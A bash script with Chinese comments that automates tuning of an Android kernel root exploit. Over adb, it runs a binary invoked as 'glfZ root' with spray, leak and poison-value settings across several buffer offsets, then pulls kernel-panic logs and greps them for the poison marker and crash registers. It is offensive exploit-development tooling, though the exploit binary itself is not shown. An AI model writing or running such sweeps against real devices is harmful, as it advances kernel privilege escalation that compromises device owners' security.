#!/bin/bash
# 扫 G12_BUF_OFF：判据 = KP 里是否出现毒值 0xdeadc0d6 / 崩点是否变化
ADB="adb -s 192.168.31.142:5555"; BIN=/data/deepseek_harness_projects/dsh-go-repos/tmp/root/bin/glf.p49
BASE="G12_TEXT_BASE=0xffffff8008080000 G12_LEAK_VERIFY=1 G12_W_TIMEOUT_MS=3000 G12_W_TIMEOUT_ABS=1 G12_RQ_DELAY_MS=50 G12_CLEAN_PS=1 G12_PS_NFDS=320 G12_PS_MARK=1 G12_T2_DELAY=500 G12_TRIG_N=1 G12_PARK_FOREVER=1 G12_NO_EXIT=1 G12_MARK_SD=1 G12_PS_PRIO=110 G12_PS_OWNER_INIT=1 G12_PS_LK_REL=0x18 G12_MC_TARGET_ABS=0xdeadc0de G12_SPRAY_LOOP=3"
up(){ for i in $(seq 1 70); do timeout 8 $ADB connect 192.168.31.142:5555 >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); [ -n "$U" ] && [ "$U" -gt 12 ] 2>/dev/null && { echo "$U"; return 0; }; sleep 14; done; return 1; }
one(){
  local B=$1; local U0; U0=$(up) || { echo "B=$B NO_DEVICE"; return; }
  timeout 30 $ADB shell 'rm -f /sdcard/gl_marks.txt' >/dev/null 2>&1
  timeout 90 $ADB push "$BIN" /data/local/tmp/glfZ >/dev/null 2>&1
  local M0; M0=$(timeout 20 $ADB shell 'md5sum /data/local/tmp/glfZ'|cut -d' ' -f1|tr -d '\r')
  local KP0; KP0=$(timeout 20 $ADB shell 'ls -t /data/log/dumpstate_lastkmsg_*_KP.log.gz 2>/dev/null|head -1' 2>/dev/null|tr -d '\r')
  echo "--- BUF_OFF=$B md5=$M0 uptime0=$U0"
  timeout 100 $ADB shell "cd /data/local/tmp && $BASE G12_BUF_OFF=$B timeout 25 ./glfZ root" >/tmp/out_$B.txt 2>&1
  sleep 4
  local U1; U1=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); echo "    uptime1=${U1:-none}"
  [ -n "$U1" ] && [ "$U1" -gt "$U0" ] 2>/dev/null && echo "    verdict=ALIVE"
  mkdir -p /data/deepseek_harness_projects/dsh-go-repos/tmp/root/kp
  # 等新 KP
  for j in $(seq 1 22); do
    timeout 8 $ADB connect 192.168.31.142:5555 >/dev/null 2>&1
    local KN; KN=$(timeout 14 $ADB shell 'ls -t /data/log/dumpstate_lastkmsg_*_KP.log.gz 2>/dev/null|head -1' 2>/dev/null|tr -d '\r')
    if [ -n "$KN" ] && [ "$KN" != "$KP0" ]; then
      timeout 180 $ADB pull "$KN" /data/deepseek_harness_projects/dsh-go-repos/tmp/root/kp/ >/dev/null 2>&1
      echo "    kp=$(basename $KN)"
      ( cd /data/deepseek_harness_projects/dsh-go-repos && python3 - "$B" "$(basename $KN)" <<'PY'
import sys,zipfile
b,name=sys.argv[1],sys.argv[2]
try:
    z=zipfile.ZipFile("tmp/root/kp/"+name); t=max((z.read(x) for x in z.namelist()),key=len).decode('utf-8','replace')
except Exception as e: print("    kp read fail",e); raise SystemExit
import re
def g(p):
    i=t.find(p); return t[max(0,i-20):i+110].replace("\n"," | ") if i>0 else "none"
print("    pc:",g("pc :")[:110])
print("    lr:",g("lr :")[:110])
print("    poison(deadc0d6):", t.count("deadc0d6"), " deadc0d:", t.count("deadc0d"))
print("    marks:", open("/tmp/marks_%s.txt"%b).read()[:400] if __import__("os").path.exists("/tmp/marks_%s.txt"%b) else "")
PY
      ) 
      break
    fi
    sleep 15
  done
  timeout 20 $ADB shell 'cat /sdcard/gl_marks.txt 2>/dev/null' 2>/dev/null|tr -d '\r'|tr '\n' '|'|head -c 700 > /tmp/marks_$B.txt
  echo "    marks: $(cat /tmp/marks_$B.txt)"
}
echo "=== boff sweep start $(date +%H:%M:%S) ==="
for B in 0x3cd8 0x3c58 0x3c60 0x3c50; do one $B; done
echo "=== sweep done $(date +%H:%M:%S) ==="
